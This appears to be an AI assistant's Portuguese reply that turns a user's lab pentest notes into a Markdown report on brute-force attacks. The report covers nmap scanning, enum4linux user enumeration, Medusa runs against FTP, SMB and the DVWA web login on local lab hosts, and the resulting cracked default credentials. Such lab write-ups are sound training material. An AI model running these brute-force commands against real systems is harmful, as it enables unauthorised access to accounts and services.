Claro\! Organizar anotações de um pentest é fundamental. Um bom relatório em Markdown não só ajuda a entender os passos, mas também facilita a consulta futura.

Aqui está uma versão do seu arquivo `.md` reorganizada para ficar mais clara, limpa e profissional. Eu usei cabeçalhos, blocos de código com destaque de sintaxe e listas para estruturar a informação.

Você pode copiar e colar o conteúdo abaixo diretamente no seu arquivo.

-----

-----

# Relatório de Pentest: Ataques de Força Bruta

Este documento detalha os passos realizados para identificar e explorar serviços vulneráveis a ataques de força bruta em um alvo na rede local.

## 1\. Fase de Reconhecimento (Scanning)

O primeiro passo foi identificar as portas abertas e os serviços em execução no alvo.

### 1.1. Definição do Alvo

A variável de ambiente `IP` foi definida com o endereço do alvo para facilitar a execução dos comandos.

```bash
export IP=10.0.2.4
```

### 1.2. Varredura com Nmap

Foi utilizada a ferramenta **Nmap** para escanear o alvo. O comando abaixo foi executado para identificar portas abertas, serviços e versões.

```bash
nmap -sC -sV -Pn --open $IP -o nmap_results.txt
```

  * `-sC`: Utiliza scripts padrão para obter mais informações.
  * `-sV`: Tenta determinar a versão dos serviços em execução.
  * `-Pn`: Não realiza ping, tratando o host como sempre online.
  * `--open`: Mostra apenas as portas que estão abertas.
  * `-o`: Salva a saída no formato especificado (neste caso, `nmap_results.txt`).

### 1.3. Resultados do Nmap (Resumo)

A varredura revelou vários serviços expostos, incluindo:

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1
23/tcp  open  telnet      Linux telnetd
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.0.20-Debian
```

-----

## 2\. Fase de Enumeração e Preparação

Com base nos serviços identificados, o próximo passo foi enumerar usuários e preparar as listas de palavras (*wordlists*) para o ataque.

### 2.1. Enumeração de Usuários

A ferramenta **enum4linux** foi utilizada para extrair nomes de usuários do serviço Samba. Após a extração, a lista foi filtrada para conter apenas os nomes mais prováveis:
`msfadmin`, `user`, `backup` e `games`.

### 2.2. Criação da Wordlist

Para simplificar o ataque, uma única *wordlist* foi criada contendo os usuários enumerados, que seria usada tanto para nomes de usuário quanto para senhas.

```bash
echo "msfadmin\nuser\nbackup\ngames" > lista.txt
```

-----

## 3\. Fase de Exploração (Ataques de Força Bruta)

A ferramenta **Medusa** foi escolhida para realizar os ataques de força bruta nos serviços identificados.

### 3.1. Ataque ao FTP (Porta 21)

O serviço FTP foi o primeiro alvo.

#### Comando

```bash
medusa -h $IP -U lista.txt -P lista.txt -M ftp -t 6 -O sucesso_ftp.txt
```

  * `-h`: Host alvo.
  * `-U`: Arquivo com a lista de usuários.
  * `-P`: Arquivo com a lista de senhas.
  * `-M`: Módulo do serviço a ser atacado (ftp).
  * `-t`: Número de threads paralelas.
  * `-O`: Arquivo para salvar os resultados bem-sucedidos.

#### Resultado

O ataque foi bem-sucedido, encontrando duas credenciais válidas:

```
ACCOUNT FOUND: [ftp] Host: 10.0.2.4 User: msfadmin Password: msfadmin [SUCCESS]
ACCOUNT FOUND: [ftp] Host: 10.0.2.4 User: user     Password: user     [SUCCESS]
```

#### Validação do Acesso

O acesso foi confirmado conectando-se ao serviço FTP com a credencial `msfadmin:msfadmin`.

```ftp
ftp> ls -la
229 Entering Extended Passive Mode (|||62867|).
150 Here comes the directory listing.
drwxr-xr-x    5 1000     1000         4096 May 20  2012 .
drwxr-xr-x    6 0        0            4096 Apr 16  2010 ..
-rw-r--r--    1 1000     1000          586 Mar 16  2010 .profile
drwxr-xr-x    6 1000     1000         4096 Apr 28  2010 vulnerable
226 Directory send OK.
```

### 3.2. Ataque ao SMB (Porta 445)

O serviço SMB foi o segundo alvo, usando o módulo `smbnt` do Medusa.

#### Comando

```bash
medusa -h $IP -U lista.txt -P lista.txt -M smbnt -t 6 -O sucesso_smb.txt
```

#### Resultado

O ataque também encontrou as mesmas credenciais válidas no serviço SMB.

```
ACCOUNT FOUND: [smbnt] Host: 10.0.2.4 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
ACCOUNT FOUND: [smbnt] Host: 10.0.2.4 User: user     Password: user     [SUCCESS (ADMIN$ - Access Allowed)]
```

#### Validação do Acesso

A listagem de compartilhamentos foi realizada com a ferramenta **smbclient**, confirmando o acesso.

```
smbclient -L //10.0.2.4 -U msfadmin

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        IPC$            IPC       IPC Service
        ADMIN$          IPC       IPC Service
```

### 3.3. Ataque a Aplicação Web (DVWA)

Finalmente, um ataque de força bruta foi direcionado à página de login da aplicação web DVWA.

#### Comando

O comando do Medusa foi customizado para interagir com o formulário de login HTML.

```bash
medusa -h 127.0.0.1 -U users.txt -P pass.txt -M http \
 -m PAGE:'/DVWA/login.php' \
 -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
 -m 'FAIL=Login failed' -t 6
```

#### Resultado

O ataque revelou a credencial de administrador da aplicação.

```
ACCOUNT FOUND: [http] Host: 127.0.0.1 User: admin Password: password [SUCCESS]
```
